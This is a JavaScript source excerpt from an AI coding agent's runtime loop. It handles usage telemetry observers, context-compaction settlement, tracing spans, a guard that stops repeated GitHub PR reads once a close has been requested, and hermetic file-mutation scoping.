function _workflowProviderRequestId(workflowEffectId, source, sequence) {
  if (!workflowEffectId) return null;
  return `ccwf_${createHash("sha256")
    .update(
      `${workflowEffectId}\0${String(source || "model")}\0${String(sequence)}`,
      "utf8",
    )
    .digest("hex")}`;
}

function _workflowToolEffectBinding(
  workflowEffectId,
  sequence,
  toolCallId,
  toolName,
) {
  if (!workflowEffectId) return null;
  if (
    !Number.isSafeInteger(sequence) ||
    sequence < 1 ||
    typeof toolCallId !== "string" ||
    !WORKFLOW_TOOL_CALL_ID_RE.test(toolCallId) ||
    typeof toolName !== "string" ||
    !toolName
  ) {
    const error = new TypeError(
      "workflow-bound tool call identity is malformed",
    );
    error.code = "CC_WORKFLOW_CHILD_EFFECT_IDENTITY_INVALID";
    throw error;
  }
  const childEffectId = `sha256:${createHash("sha256")
    .update(
      `${workflowEffectId}\0tool\0${String(sequence)}\0${toolCallId}\0${toolName}`,
      "utf8",
    )
    .digest("hex")}`;
  return Object.freeze({
    workflowEffectProtocol: WORKFLOW_CHILD_EFFECT_PROTOCOL,
    workflowEffectId,
    workflowChildEffectId: childEffectId,
    workflowChildSequence: sequence,
  });
}

function _workflowNestedToolOutcomeUnknown(binding, toolName, result) {
  if (!binding || safeMcpProperty(result, "outcomeUnknown") !== true) {
    return null;
  }
  const error = new Error(
    `Workflow-bound nested tool ${toolName} has an unknown outcome and requires reconciliation`,
  );
  error.code = "CC_WORKFLOW_NESTED_TOOL_OUTCOME_UNKNOWN";
  error.workflowEffectOutcomeUnknown = true;
  error.workflowEffectId = binding.workflowEffectId;
  error.workflowChildEffectId = binding.workflowChildEffectId;
  return error;
}

function _takeCompactionProviderReceipt(call, workflowEffectId) {
  if (!call?.providerReceipt || call.providerReceiptEmitted) return null;
  call.providerReceiptEmitted = true;
  return {
    type: "provider-request-receipt",
    callId: call.callId,
    workflowEffectId,
    callSequence: call.callSequence,
    source: "semantic-compaction",
    ...call.providerReceipt,
  };
}

function _workflowCompactionOutcomeUnknown(
  cause,
  code = "CC_WORKFLOW_COMPACTION_PROVIDER_OUTCOME_UNKNOWN",
  message = "Workflow-bound semantic compaction provider outcome is unknown",
) {
  const error = new Error(message, cause ? { cause } : undefined);
  error.code = code;
  error.workflowEffectOutcomeUnknown = true;
  error.compactionFailureReported = false;
  return error;
}

function _markWorkflowCompactionFailureReported(error) {
  if (error?.workflowEffectOutcomeUnknown === true) {
    error.compactionFailureReported = true;
  }
  return error;
}

function _snapshotProviderRequestReceipt(
  value,
  expectedClientRequestId,
  expectedProvider,
) {
  if (value == null) return null;
  if (isProxy(value)) {
    throw new TypeError("provider request receipt must not be a Proxy");
  }
  const descriptors = Object.getOwnPropertyDescriptors(value);
  const expectedFields = [
    "clientRequestId",
    "independentlyReadable",
    "protocol",
    "provider",
    "requestId",
    "requestIdentitySemantics",
    "responseId",
  ];
  const fields = Object.keys(descriptors).sort();
  const hasOnlyDataFields =
    fields.length === expectedFields.length &&
    fields.every(
      (field, index) =>
        field === expectedFields[index] &&
        Object.hasOwn(descriptors[field], "value") &&
        descriptors[field].enumerable === true,
    );
  if (
    !value ||
    typeof value !== "object" ||
    Array.isArray(value) ||
    !hasOnlyDataFields ||
    descriptors.protocol.value !== "cc-provider-request-receipt/v1" ||
    !/^[a-z0-9][a-z0-9._-]{0,63}$/.test(descriptors.provider.value || "") ||
    descriptors.provider.value !== expectedProvider ||
    descriptors.clientRequestId.value !== expectedClientRequestId ||
    descriptors.requestIdentitySemantics.value !== "trace-only" ||
    descriptors.independentlyReadable.value !== false
  ) {
    throw new TypeError("provider request receipt is malformed");
  }
  const requestId = _providerReceiptId(descriptors.requestId.value);
  const responseId = _providerReceiptId(descriptors.responseId.value);
  if (!requestId && !responseId) {
    throw new TypeError("provider request receipt has no provider identifier");
  }
  return Object.freeze({
    protocol: "cc-provider-request-receipt/v1",
    provider: descriptors.provider.value,
    clientRequestId: expectedClientRequestId,
    requestId,
    responseId,
    requestIdentitySemantics: "trace-only",
    independentlyReadable: false,
  });
}

function _runtimeUsageBoundaryFailure(error, code, fallbackMessage) {
  const failure =
    error && (typeof error === "object" || typeof error === "function")
      ? error
      : new Error(fallbackMessage);
  try {
    failure.runtimeLedgerPersistence = true;
    if (!failure.code && code) failure.code = code;
  } catch {
    const wrapped = new Error(fallbackMessage, { cause: error });
    wrapped.runtimeLedgerPersistence = true;
    wrapped.code = code;
    return wrapped;
  }
  return failure;
}

/**
 * Strict child loops are consumed inside executeTool, so their yielded model
 * boundaries cannot reach the parent host before provider work. Require the
 * parent's synchronous persistence observer and prewrite one conservative
 * subagent call. The matching unknown event is forwarded after child settlement.
 */
function _notifyStrictUsageBoundary(observer, boundary) {
  if (typeof observer !== "function") {
    throw _runtimeUsageBoundaryFailure(
      null,
      "CC_USAGE_BOUNDARY_OBSERVER_REQUIRED",
      "Strict child usage telemetry requires a synchronous boundary observer",
    );
  }
  let observation;
  try {
    observation = observer(boundary);
  } catch (error) {
    throw _runtimeUsageBoundaryFailure(
      error,
      "CC_USAGE_BOUNDARY_PERSISTENCE_FAILED",
      "Child usage boundary persistence failed",
    );
  }
  let isThenable = false;
  try {
    isThenable = Boolean(observation && typeof observation.then === "function");
  } catch (error) {
    throw _runtimeUsageBoundaryFailure(
      error,
      "CC_USAGE_BOUNDARY_OBSERVER_ASYNC",
      "Child usage boundary observer must be synchronous",
    );
  }
  if (isThenable) {
    void Promise.resolve(observation).catch(() => {});
    throw _runtimeUsageBoundaryFailure(
      null,
      "CC_USAGE_BOUNDARY_OBSERVER_ASYNC",
      "Child usage boundary observer must be synchronous",
    );
  }
}

function _notifyStrictUsageSettlement(observer, settlement) {
  if (typeof observer !== "function") {
    throw _runtimeUsageBoundaryFailure(
      null,
      "CC_USAGE_SETTLEMENT_OBSERVER_REQUIRED",
      "Strict child usage telemetry requires a synchronous settlement observer",
    );
  }
  let observation;
  try {
    observation = observer(settlement);
  } catch (error) {
    throw _runtimeUsageBoundaryFailure(
      error,
      "CC_USAGE_SETTLEMENT_PERSISTENCE_FAILED",
      "Child usage settlement persistence failed",
    );
  }
  let isThenable = false;
  try {
    isThenable = Boolean(observation && typeof observation.then === "function");
  } catch (error) {
    throw _runtimeUsageBoundaryFailure(
      error,
      "CC_USAGE_SETTLEMENT_OBSERVER_ASYNC",
      "Child usage settlement observer must be synchronous",
    );
  }
  if (isThenable) {
    void Promise.resolve(observation).catch(() => {});
    throw _runtimeUsageBoundaryFailure(
      null,
      "CC_USAGE_SETTLEMENT_OBSERVER_ASYNC",
      "Child usage settlement observer must be synchronous",
    );
  }
}

function _notifyStrictProviderReceipt(observer, receipt) {
  if (typeof observer !== "function") return;
  let observation;
  try {
    observation = observer(receipt);
  } catch (error) {
    throw _runtimeUsageBoundaryFailure(
      error,
      "CC_USAGE_RECEIPT_PERSISTENCE_FAILED",
      "Child provider receipt persistence failed",
    );
  }
  let isThenable = false;
  try {
    isThenable = Boolean(observation && typeof observation.then === "function");
  } catch (error) {
    throw _runtimeUsageBoundaryFailure(
      error,
      "CC_USAGE_RECEIPT_OBSERVER_ASYNC",
      "Child provider receipt observer must be synchronous",
    );
  }
  if (isThenable) {
    void Promise.resolve(observation).catch(() => {});
    throw _runtimeUsageBoundaryFailure(
      null,
      "CC_USAGE_RECEIPT_OBSERVER_ASYNC",
      "Child provider receipt observer must be synchronous",
    );
  }
}

function _notifyStrictToolObserver(observer, event, phase) {
  const upper = phase.toUpperCase();
  if (typeof observer !== "function") {
    throw _runtimeUsageBoundaryFailure(
      null,
      `CC_TOOL_${upper}_OBSERVER_REQUIRED`,
      `Strict child tool ${phase} requires a synchronous persistence observer`,
    );
  }
  let observation;
  try {
    observation = observer(event);
  } catch (error) {
    throw _runtimeUsageBoundaryFailure(
      error,
      `CC_TOOL_${upper}_PERSISTENCE_FAILED`,
      `Child tool ${phase} persistence failed`,
    );
  }
  if (observation && typeof observation.then === "function") {
    void Promise.resolve(observation).catch(() => {});
    throw _runtimeUsageBoundaryFailure(
      null,
      `CC_TOOL_${upper}_OBSERVER_ASYNC`,
      `Child tool ${phase} observer must be synchronous`,
    );
  }
}

function _notifyStrictRetryObserver(observer, args) {
  if (typeof observer !== "function") {
    throw _runtimeUsageBoundaryFailure(
      null,
      "CC_RETRY_OBSERVER_REQUIRED",
      "Strict child streaming retry requires a synchronous persistence observer",
    );
  }
  let observation;
  try {
    observation = observer(...args);
  } catch (error) {
    throw _runtimeUsageBoundaryFailure(
      error,
      "CC_RETRY_PERSISTENCE_FAILED",
      "Child streaming retry persistence failed",
    );
  }
  if (observation && typeof observation.then === "function") {
    void Promise.resolve(observation).catch(() => {});
    throw _runtimeUsageBoundaryFailure(
      null,
      "CC_RETRY_OBSERVER_ASYNC",
      "Child streaming retry observer must be synchronous",
    );
  }
}

function _assertStrictUsageObserver(observer, phase) {
  if (typeof observer !== "function") {
    throw _runtimeUsageBoundaryFailure(
      null,
      `CC_USAGE_${phase.toUpperCase()}_OBSERVER_REQUIRED`,
      `Strict child usage telemetry requires a synchronous ${phase} observer`,
    );
  }
}

function _autoCompactionUsageState(options) {
  let state = _autoCompactionUsageStates.get(options);
  if (!state) {
    state = { calls: [], callSequence: null };
    _autoCompactionUsageStates.set(options, state);
  }
  return state;
}

/**
 * Wrap only the compressor's actual provider-query seam. `shouldAutoCompact`,
 * microcompact, and extractive/count-only compaction never enter this wrapper,
 * so they cannot manufacture a billable-call boundary.
 */
function _instrumentAutoCompactorUsage(compactor, options) {
  if (!compactor || typeof compactor.llmQuery !== "function") return compactor;
  const installed = _autoCompactorInstrumentation.get(compactor);
  if (
    installed?.options === options &&
    compactor.llmQuery === installed.wrapper
  ) {
    return compactor;
  }

  const original = installed?.original || compactor.llmQuery;
  const state = _autoCompactionUsageState(options);
  const wrapper = async function instrumentedCompactionQuery(...args) {
    const workflowEffectId = _normalizeWorkflowEffectId(
      options.workflowEffectId,
    );
    const callSequence =
      Number.isSafeInteger(state.callSequence) && state.callSequence > 0
        ? state.callSequence
        : null;
    if (workflowEffectId && callSequence == null) {
      throw _runtimeUsageBoundaryFailure(
        null,
        "CC_COMPACTION_REQUEST_SEQUENCE_REQUIRED",
        "Workflow-bound semantic compaction requires a stable call sequence",
      );
    }
    const providerRequestId = _workflowProviderRequestId(
      workflowEffectId,
      "semantic-compaction",
      callSequence,
    );
    const call = {
      callId: _newModelUsageCallId("semantic-compaction"),
      provider: options.provider || "ollama",
      model: options.model || "unknown",
      source: "semantic-compaction",
      workflowEffectId,
      callSequence,
      providerRequestId,
      providerReceipt: null,
      observerError: null,
      observerFailed: false,
      boundaryNotified: false,
    };
    state.calls.push(call);
    const boundaryEvent = {
      type: "model-usage-started",
      callId: call.callId,
      provider: call.provider,
      model: call.model,
      source: call.source,
      ...(providerRequestId
        ? {
            workflowEffectId,
            callSequence,
            providerRequestId,
            requestIdentitySemantics: "trace-only",
          }
        : {}),
    };
    try {
      if (typeof options.onUsageBoundary === "function") {
        // Synchronous and before `original`: a host can durably append the
        // start row, and any append failure prevents provider spend.
        const observation = options.onUsageBoundary(boundaryEvent);
        if (observation && typeof observation.then === "function") {
          void Promise.resolve(observation).catch(() => {});
          const error = new Error(
            "Automatic compaction usage boundary observer must be synchronous",
          );
          error.code = "CC_USAGE_BOUNDARY_OBSERVER_ASYNC";
          throw error;
        }
        call.boundaryNotified = true;
      }
      if (
        providerRequestId &&
        typeof options.onProviderRequestBoundary === "function"
      ) {
        const observation = options.onProviderRequestBoundary(boundaryEvent);
        if (observation && typeof observation.then === "function") {
          void Promise.resolve(observation).catch(() => {});
          throw _runtimeUsageBoundaryFailure(
            null,
            "CC_PROVIDER_REQUEST_BOUNDARY_ASYNC",
            "Provider request boundary observer must be synchronous",
          );
        }
      }
    } catch (error) {
      call.observerError = error;
      call.observerFailed = true;
      throw error;
    }

    const requestBinding = providerRequestId
      ? Object.freeze({
          workflowEffectId,
          callSequence,
          source: "semantic-compaction",
          providerRequestId,
          requestIdentitySemantics: "trace-only",
        })
      : null;
    try {
      const result = await original.apply(
        this,
        requestBinding ? [...args, requestBinding] : args,
      );
      // Keep validated provider-returned usage private to this actual call.
      // It is not settled yet: the host consumes token-usage exactly once.
      try {
        call.returnedUsage = projectRuntimeTokenUsage({
          callId: call.callId,
          provider: result?.provider || call.provider,
          model: result?.model || call.model,
          source: call.source,
          usage: result?.usage,
        });
        if (result?.callId && result.callId !== call.callId)
          call.returnedUsage = null;
      } catch {
        call.returnedUsage = null;
      }
      call.providerReceipt = providerRequestId
        ? _snapshotProviderRequestReceipt(
            result?.providerReceipt,
            providerRequestId,
            call.provider,
          )
        : null;
      return result;
    } catch (error) {
      call.returnedUsage = null;
      if (workflowEffectId) {
        throw _workflowCompactionOutcomeUnknown(error);
      }
      throw error;
    }
  };

  try {
    compactor.llmQuery = wrapper;
  } catch (error) {
    if (options.strictUsageTelemetry === true) {
      throw _runtimeUsageBoundaryFailure(
        error,
        "CC_COMPACTION_USAGE_INSTRUMENTATION_REQUIRED",
        "Strict semantic compaction requires an instrumentable provider boundary",
      );
    }
    // A frozen injected compactor cannot be instrumented safely. Production
    // PromptCompressor instances are mutable; legacy injected fakes stay as-is.
    return compactor;
  }
  if (compactor.llmQuery === wrapper) {
    _autoCompactorInstrumentation.set(compactor, {
      original,
      options,
      wrapper,
    });
  } else if (options.strictUsageTelemetry === true) {
    throw _runtimeUsageBoundaryFailure(
      null,
      "CC_COMPACTION_USAGE_INSTRUMENTATION_REQUIRED",
      "Strict semantic compaction requires an instrumentable provider boundary",
    );
  }
  return compactor;
}

/**
 * Lazily build (and cache on `options`) the PromptCompressor used for in-loop
 * auto-compaction. Returns null when the feature is off or the module can't be
 * loaded — callers treat that as "don't compact". Cached (including null) so we
 * import once per run, not once per iteration.
 */
const evolutionAutoCompactors = new WeakMap();

async function _getAutoCompactor(options) {
  const evolutionIngress =
    options.evolutionIngress == null
      ? null
      : captureAgentEvolutionIngress(options.evolutionIngress);
  // The only ingress with this marker is the frozen Vitest sentinel admitted
  // by the test capture seam. Production ingress instances remain branded and
  // therefore always require the owned canonical compactor below.
  if (
    evolutionIngress !== null &&
    evolutionIngress.testOnlyUnownedCompaction !== true &&
    (typeof options.compactionLlmQuery === "function" ||
      (options._autoCompactor != null &&
        evolutionAutoCompactors.get(options._autoCompactor) !==
          evolutionIngress))
  ) {
    const error = new TypeError(
      "Evolution auto-compaction requires the canonical model transport and owned compressor",
    );
    error.code = "CC_AGENT_EVOLUTION_INGRESS_FAILED";
    throw error;
  }
  if (Object.prototype.hasOwnProperty.call(options, "_autoCompactor")) {
    return _instrumentAutoCompactorUsage(options._autoCompactor, options);
  }
  let compressor = null;
  let canonicalRequired = false;
  try {
    const { feature } = await import("../lib/feature-flags.js");
    const { resolveCliContextMemoryCutover } =
      await import("../lib/context-memory-kernel/authority.js");
    const cutover = resolveCliContextMemoryCutover({
      env: options.contextMemoryEnv || process.env,
      scopeKey: options.sessionId
        ? `cli:session:${options.sessionId}`
        : "cli:live-session",
    });
    canonicalRequired = cutover.canonical;
    if (feature("PROMPT_COMPRESSOR") || cutover.canonical) {
      const { PromptCompressor } =
        await import("../harness/prompt-compressor.js");
      const llmQuery =
        typeof options.compactionLlmQuery === "function"
          ? options.compactionLlmQuery
          : options.chatFn
            ? null
            : async (prompt, requestBinding = null) => {
                const maxOutputTokens = Math.min(
                  4096,
                  Math.max(
                    256,
                    Number(options.compactionMaxOutputTokens) || 2048,
                  ),
                );
                const response = await chatWithTools(
                  [{ role: "user", content: prompt }],
                  {
                    ...options,
                    contextEngine: null,
                    contextMemorySkipPlanning: true,
                    enabledToolNames: [],
                    extraToolDefinitions: [],
                    hostManagedToolPolicy: null,
                    onToken: undefined,
                    onStall: undefined,
                    onStreamRetry: undefined,
                    // Summary spend is settled once at the compactor boundary.
                    // A second transport attempt would bypass that accounting.
                    disableTransportRetry: true,
                    providerRequestId:
                      requestBinding?.providerRequestId || undefined,
                    maxOutputTokens,
                  },
                );
                return {
                  summary: response?.message?.content || "",
                  usage: response?.usage || null,
                  provider: options.provider || "ollama",
                  model: options.model || "unknown",
                  providerReceipt: response?.providerReceipt || null,
                };
              };
      compressor = new PromptCompressor({
        model: options.model,
        provider: options.provider,
        baseUrl: options.baseUrl,
        contextMemoryModelWindowTokens: options.contextMemoryModelWindowTokens,
        llmQuery,
        summaryInputMaxChars: options.compactionInputMaxChars,
      });
      compressor = _instrumentAutoCompactorUsage(compressor, options);
      if (cutover.canonical) {
        const compatibilitySummarizer = compressor;
        const { compactLiveMessagesCanonical } =
          await import("../lib/context-memory-kernel/live-compaction.js");
        compressor = {
          canonicalKernel: true,
          shouldAutoCompact: (messages) =>
            compatibilitySummarizer.shouldAutoCompact(messages),
          compress: async (messages, compressOptions = {}) => {
            return compactLiveMessagesCanonical(messages, {
              compressor: compatibilitySummarizer,
              compressOptions,
              requiredUserBindings: compressOptions.requiredUserBindings,
              sessionId: options.sessionId,
              operationId: `auto-${randomUUID()}`,
              provider: options.provider || "ollama",
              model: options.model || "unknown",
              env: options.contextMemoryEnv || process.env,
              persist: options.persistCompaction !== false,
              trigger: "auto",
              ...(typeof options.onCompaction === "function"
                ? { commit: options.onCompaction }
                : {}),
            });
          },
        };
      }
    }
  } catch (error) {
    if (canonicalRequired) throw error;
    if (error?.code === "CC_AGENT_EVOLUTION_INGRESS_FAILED") throw error;
    compressor = null;
  }
  if (evolutionIngress !== null && compressor !== null)
    evolutionAutoCompactors.set(compressor, evolutionIngress);
  try {
    options._autoCompactor = compressor;
  } catch {
    // options may be frozen — fine, we just re-import next iteration
  }
  return compressor;
}

function _compactionTokenUsage(stats) {
  const summaryUsage = stats?.summaryUsage;
  if (
    !summaryUsage ||
    typeof summaryUsage !== "object" ||
    Array.isArray(summaryUsage) ||
    !_isNonNegativeSafeInteger(summaryUsage.inputTokens) ||
    !_isNonNegativeSafeInteger(summaryUsage.outputTokens)
  ) {
    return null;
  }
  const optionalTokenCount = (key) => {
    if (!Object.prototype.hasOwnProperty.call(summaryUsage, key)) return 0;
    return _isNonNegativeSafeInteger(summaryUsage[key])
      ? summaryUsage[key]
      : null;
  };
  const cacheReadTokens = optionalTokenCount("cacheReadTokens");
  const cacheCreationTokens = optionalTokenCount("cacheCreationTokens");
  if (cacheReadTokens == null || cacheCreationTokens == null) return null;
  return {
    input_tokens: summaryUsage.inputTokens,
    output_tokens: summaryUsage.outputTokens,
    cache_read_input_tokens: cacheReadTokens,
    cache_creation_input_tokens: cacheCreationTokens,
  };
}

function _compactionUsageUnknownReason(stats) {
  return stats?.summaryUsageUnknownReason === "provider_usage_not_reported"
    ? "provider_usage_not_reported"
    : "provider_transport_outcome_unknown";
}

function _sameMessageSnapshot(messages, expectedMessages) {
  return (
    messages.length === expectedMessages.length &&
    messages.every((message, index) => message === expectedMessages[index])
  );
}

function _compactionSettlementError(code, message, cause = null) {
  const error = new Error(message, cause ? { cause } : undefined);
  error.code = code;
  return error;
}

/**
 * Settle one automatic compaction candidate before changing the live array.
 * Provider work has already completed when this runs. The actual canonical
 * compare-and-append remains synchronous, so no JavaScript turn can interleave
 * between the durable CAS and the in-memory replacement.
 */
async function _settleAutomaticCompaction({
  messages,
  liveExpectedMessages,
  authorityExpectedMessages,
  compacted,
  stats,
  options,
  trigger = "auto",
}) {
  if (!_sameMessageSnapshot(messages, liveExpectedMessages)) {
    throw _compactionSettlementError(
      "SESSION_REVISION_STALE",
      "Session messages changed while automatic compaction was running",
    );
  }

  let settlement = null;
  if (stats?.canonicalAlreadySettled === true) {
    settlement = stats.canonicalReceipt || null;
  } else if (typeof options.onCompaction === "function") {
    if (options.onCompaction.constructor?.name === "AsyncFunction") {
      throw _compactionSettlementError(
        "CC_COMPACTION_SETTLEMENT_ASYNC",
        "Automatic compaction settlement must be synchronous",
      );
    }
    settlement = options.onCompaction(stats, compacted, {
      expectedMessages: authorityExpectedMessages,
      liveExpectedMessages,
      trigger,
    });
  } else if (options.sessionId && options.persistCompaction !== false) {
    const store = await import("../harness/jsonl-session-store.js");
    if (!_sameMessageSnapshot(messages, liveExpectedMessages)) {
      throw _compactionSettlementError(
        "SESSION_REVISION_STALE",
        "Session messages changed before automatic compaction settlement",
      );
    }
    if (store.sessionExists(options.sessionId)) {
      settlement = store.appendCompactEventIfMessagesMatch(
        options.sessionId,
        {
          ...stats,
          trigger,
          messages: projectCanonicalResumeMessages(compacted, { strict: true }),
        },
        authorityExpectedMessages,
      );
    }
  }

  if (settlement && typeof settlement.then === "function") {
    // Observe a late rejection but never await/retry an authority settlement
    // whose commit state may already be unknown.
    void Promise.resolve(settlement).catch(() => {});
    throw _compactionSettlementError(
      "CC_COMPACTION_SETTLEMENT_ASYNC",
      "Automatic compaction settlement must be synchronous",
    );
  }
  if (!_sameMessageSnapshot(messages, liveExpectedMessages)) {
    throw _compactionSettlementError(
      "CC_COMPACTION_LOCAL_STATE_CHANGED",
      "Live messages changed after automatic compaction settlement",
    );
  }
  messages.splice(0, messages.length, ...compacted);
  return settlement;
}

/**
 * Run `fn` inside an OpenTelemetry span when `options.recorder` is attached,
 * else run it bare (zero overhead on the un-instrumented path). `onResult`
 * gets (span, result) to stamp result-derived attributes (token usage, tool
 * status). An exception is recorded on the span (category `errCategory`) and
 * re-thrown so the loop's own error handling is unchanged. Kept dependency-free
 * — the recorder is the OTel-shaped TelemetryRecorder passed in by the caller
 * (eval / a future `--otlp` agent flag); the real agent loop now EMITS
 * model/tool/retry spans, not just eval.
 */
async function _withSpan(recorder, name, attrs, fn, onResult, errCategory) {
  if (!recorder || typeof recorder.startSpan !== "function") return fn();
  const span = recorder.startSpan(name, attrs);
  try {
    const r = await fn(span);
    if (onResult) {
      try {
        onResult(span, r);
      } catch {
        /* attribute stamping is best-effort */
      }
    }
    span.end();
    return r;
  } catch (err) {
    try {
      span.recordException(
        name === "agent.model" ? { message: "Provider request failed" } : err,
        errCategory || "error",
      );
      span.end();
    } catch {
      /* span teardown is best-effort */
    }
    throw err;
  }
}

/** Normalize the varied provider usage shapes into input/output/cache tokens. */
function _usageTokens(usage) {
  if (!usage || typeof usage !== "object") return null;
  const input = usage.prompt_tokens ?? usage.input_tokens ?? null;
  const output = usage.completion_tokens ?? usage.output_tokens ?? null;
  const cacheRead =
    usage.cache_read_input_tokens ??
    usage.prompt_tokens_details?.cached_tokens ??
    null;
  const cacheWrite = usage.cache_creation_input_tokens ?? null;
  return { input, output, cacheRead, cacheWrite };
}

/**
 * Best-effort text of the first user prompt in a message list, for the
 * `--otlp-content` span attribute. Handles both string content and the
 * multimodal `[{type:"text",text}, …]` shape; returns "" when none is found.
 * Not exported (no shim-parity impact) — only the telemetry seam uses it.
 */
function extractInitialPromptText(messages) {
  if (!Array.isArray(messages)) return "";
  for (const msg of messages) {
    if (!msg || msg.role !== "user") continue;
    const content = msg.content;
    if (typeof content === "string") return content;
    if (Array.isArray(content)) {
      const text = content
        .filter((part) => part && part.type === "text" && part.text)
        .map((part) => part.text)
        .join("\n")
        .trim();
      if (text) return text;
    }
  }
  return "";
}

function isPrClosureReadCommand(name, args) {
  if (name !== "run_shell" || typeof args?.command !== "string") return false;
  const command = args.command;
  if (/(?:^|[\s;&|])gh(?:\.exe)?\s+pr\s+(?:list|view|diff)\b/iu.test(command))
    return true;
  return (
    /(?:^|[\s;&|])gh(?:\.exe)?\s+api\b/iu.test(command) &&
    /(?:\/|\b)repos\/[\w.-]+\/[\w.-]+\/(?:pulls(?:\/|\?|\s|$)|compare\/|releases(?:\?|\s|$))/iu.test(
      command,
    )
  );
}

function isPrCloseCommand(name, args) {
  return (
    name === "run_shell" &&
    typeof args?.command === "string" &&
    /(?:^|[\s;&|])gh(?:\.exe)?\s+pr\s+close\b/iu.test(args.command)
  );
}

function didSucceed(result) {
  return !(
    !result ||
    result.error ||
    result.success === false ||
    result.isError === true ||
    (Number.isInteger(result.exitCode) && result.exitCode !== 0) ||
    (Number.isInteger(result.exit_code) && result.exit_code !== 0) ||
    result.status === "running"
  );
}

class ExplicitPrCloseActionGuard {
  constructor(enabled) {
    this.enabled = enabled;
    this.readsBeforeClose = 0;
    this.closeSucceeded = false;
  }

  admission(name, args) {
    if (
      !this.enabled ||
      this.closeSucceeded ||
      !isPrClosureReadCommand(name, args)
    )
      return null;
    // One list plus one focused state lookup can establish a candidate and
    // current state. More comparison/release archaeology is not a prerequisite
    // for the user's explicit close instruction.
    if (this.readsBeforeClose++ < 2) return null;
    return {
      error:
        "[PR closure action required] The user explicitly requested closure, but repeated PR reads are continuing before any successful gh pr close. This read was not run.",
      code: "CC_PR_CLOSE_ACTION_REQUIRED",
      hint: "Use gh pr close <number> --repo <owner/repo> for an already-established target, then verify state with gh pr view <number> --repo <owner/repo> --json number,state,closedAt. Do not resume gh api compare/release investigation.",
      policy: {
        decision: "blocked",
        via: "explicit-pr-close-action-guard",
      },
    };
  }

  record(name, args, result) {
    if (isPrCloseCommand(name, args) && didSucceed(result))
      this.closeSucceeded = true;
  }
}

/**
 * Stable id for a permission GATE decision, so a denied/gated tool span can be
 * correlated with the decision that blocked it. Only gated results carry a
 * `policy` (allow-path tools execute with no distinct decision), so this returns
 * null when there's nothing to identify. Deterministic (call id + gate) — no
 * clock/RNG — so a consumer holding the tool-result's policy + tool_call_id can
 * recompute it. Not exported (no shim-parity impact) — only the telemetry seam
 * uses it.
 */
function permissionDecision(callId, tool, result) {
  return buildPermissionDecision({
    toolUseId: callId,
    tool,
    result,
  });
}

function bindFormalQualityLoopOptions(options) {
  // The launcher owns this binding. Apply it at the shared loop so direct
  // gateway/IDE callers receive the same schema and execution guard as CLI.
  // Legacy hermetic callers without a file binding retain their own boundary.
  if (
    !isFormalQualityHermeticRuntime(process.env) ||
    !Object.hasOwn(process.env, FORMAL_QUALITY_ALLOWED_FILES_ENV)
  ) {
    return options;
  }
  const allowedPaths = formalQualityAllowedFiles(process.env);
  const cwd = options.cwd || process.cwd();
  const launcherScope = normalizeExactFileMutationScope(
    { exact: true, worktreeRoot: canonicalRealpath(cwd), allowedPaths },
    { cwd },
  );
  const callerScope = normalizeExactFileMutationScope(
    options.fileMutationScope,
    {
      cwd,
    },
  );
  if (
    callerScope &&
    callerScope.allowedPaths.some((file) => !allowedPaths.includes(file))
  ) {
    throw new Error("mutation scope widens the formal quality file binding");
  }
  if (
    options.enabledToolNames != null &&
    !Array.isArray(options.enabledToolNames)
  ) {
    throw new Error("formal quality enabled tool names must be an array");
  }
  return {
    ...options,
    fileMutationScope: callerScope || launcherScope,
    hermeticExecution: true,
    exactToolNames: true,
    // Hermetic execution ignores host executors. Match that on the provider
    // side too: a same-named host executor must not suppress the path enum
    // for the built-in mutation tool that will actually execute.
    externalToolExecutors: null,
    enabledToolNames: Object.freeze(
      (options.enabledToolNames ?? FORMAL_QUALITY_FILE_TOOLS).filter((name) =>
        FORMAL_QUALITY_FILE_TOOLS.includes(name),
      ),
    ),
  };
}

export async function* agentLoop(messages, options) {
  options = bindFormalQualityLoopOptions(options);
  // Bind the actual task before compaction, runtime nudges or provider projection.
  // A new host-admitted user turn starts a new loop and receives its own binding.
  const currentUserTask = messages.findLast(
    (message) =>
      message?.role === "user" && !isRuntimeOnlySessionMessage(message),
  );
  const currentUserTaskSnapshot = currentUserTask
    ? encodePersistedMessage(currentUserTask)
    : null;
  const currentUserTaskBinding = currentUserTaskSnapshot
    ? {
        message: currentUserTaskSnapshot,
        original: currentUserTask,
        allowContentRelocation:
          messages.filter(
            (message) =>
              message?.role === "user" &&
              isDeepStrictEqual(
                encodePersistedMessage(message),
                currentUserTaskSnapshot,
              ),
          ).length === 1,
      }
    : null;
  const taskCompactionBindings = getTaskCompactionBindings(
    options.projectProviderMessages,
    messages,
    currentUserTaskBinding,
  );
  if (options.serviceTier != null) {
    resolveModelServiceTier(
      resolveModelCapabilityProfile(options),
      options.serviceTier,
    );
  }
  const executionPolicy = captureAgentExecutionPolicy(options, {
    hermetic: true,
  });
  options = {
    ...options,
    ...executionPolicy,
  };
  if (options.mcpToolCatalog != null) {
    captureMcpToolCatalog(options.mcpToolCatalog);
    // Host publication is the only live extension path. Do not let unrelated
    // caller-owned startup arrays acquire new authority during a refresh.
    options.extraToolDefinitions = Object.freeze([
      ...(options.extraToolDefinitions || []),
    ]);
    options.externalToolDescriptors = Object.freeze({
      ...options.externalToolDescriptors,
    });
    options.externalToolExecutors = Object.freeze({
      ...options.externalToolExecutors,
    });
  }
  const configuredChatFn = options.chatFn;
  const evolutionIngress =
    options.evolutionIngress == null
      ? null
      : captureAgentEvolutionIngress(options.evolutionIngress);
  let llmCall = configuredChatFn || chatWithTools;
  if (evolutionIngress !== null && configuredChatFn) {
    const { captureCanonicalFallbackChatFn } =
      await import("./fallback-model.js");
    llmCall = captureCanonicalFallbackChatFn(
      configuredChatFn,
      evolutionIngress,
    );
  }
  // Shared iteration budget — replaces hardcoded MAX_ITERATIONS.
  // When options.iterationBudget is provided (e.g. from parent agent),
  // the same budget instance is shared, so parent+child consume from one pool.
  const { IterationBudget, WarningLevel } =
    await import("../lib/iteration-budget.js");
  const budget = options.iterationBudget || new IterationBudget();
  const windowObservations =
    options.provider === "custom" && options.contextMemoryModelWindowTokens
      ? (
          await import("../lib/context-memory-kernel/context-window-observations.js")
        ).createContextWindowObservations(options)
      : null;
  const { HostResourceBudget } = await import("../lib/host-resource-budget.js");
  const hostResourceBudget =
    options.hostResourceBudget || new HostResourceBudget();
  let taskProgressTracker =
    options.taskProgressTracker || new TaskProgressTracker();
  const hostTaskProgressTracker = taskProgressTracker;
  // A subtree preflight is deliberately not an executed mutation. Keep this
  // obligation outside transcript compaction and never replay it automatically.
  const pendingSubtreeMutations = new Map();
  let subtreeMutationReprompted = false;
  let hasFileContentChanges = false;
